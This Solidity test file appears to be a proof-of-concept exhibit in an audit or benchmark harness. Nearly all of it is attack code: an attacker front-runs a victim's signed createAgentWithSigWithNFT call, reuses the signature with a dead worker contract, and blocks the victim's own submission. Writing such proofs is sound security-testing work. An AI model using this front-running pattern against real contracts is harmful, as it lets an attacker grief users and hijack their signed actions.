// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract SimpleNFT_225_L03_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 id) external {
        ownerOf[id] = to;
    }
}

contract DeadWorker_225_L03_r1 {}

contract Exploit_225_L03_r1 is ExhibitHarness {
    bytes4 constant CREATE_AGENT_SIG_WITH_NFT =
        bytes4(keccak256("createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)"));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        SimpleNFT_225_L03_r1 nft = new SimpleNFT_225_L03_r1();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        nft.mint(victim, 2);

        string memory prop = "base64Proposal";
        string memory url = "https://server.crestal.network";

        // 1. Legit signed submission before the attack (project A)
        bytes32 pidA = keccak256("projectA");
        (bytes memory sigA, ) = generateSignature(pidA, prop, url);
        bytes memory dataA = abi.encodeWithSelector(
            CREATE_AGENT_SIG_WITH_NFT, pidA, prop, workerAddress, url, sigA, uint256(1)
        );
        vm.prank(victim);
        bool okBefore = _probe("victim_signed_agent_creation", address(blueprint), dataA);
        assertTrue(okBefore, "legit before failed");

        // 2. Attacker front-runs victim's signature for project B with a dead worker
        bytes32 pidB = keccak256("projectB");
        (bytes memory sigB, ) = generateSignature(pidB, prop, url);
        address dead = address(new DeadWorker_225_L03_r1());
        vm.prank(attacker);
        blueprint.createAgentWithSigWithNFT(pidB, prop, dead, url, sigB, 2);

        // 3. Victim's intended submission for project B now reverts
        bytes memory dataB = abi.encodeWithSelector(
            CREATE_AGENT_SIG_WITH_NFT, pidB, prop, workerAddress, url, sigB, uint256(2)
        );
        vm.prank(victim);
        bool okAfter = _probe("victim_signed_agent_creation", address(blueprint), dataB);
        assertFalse(okAfter, "victim submission should be blocked");
    }
}
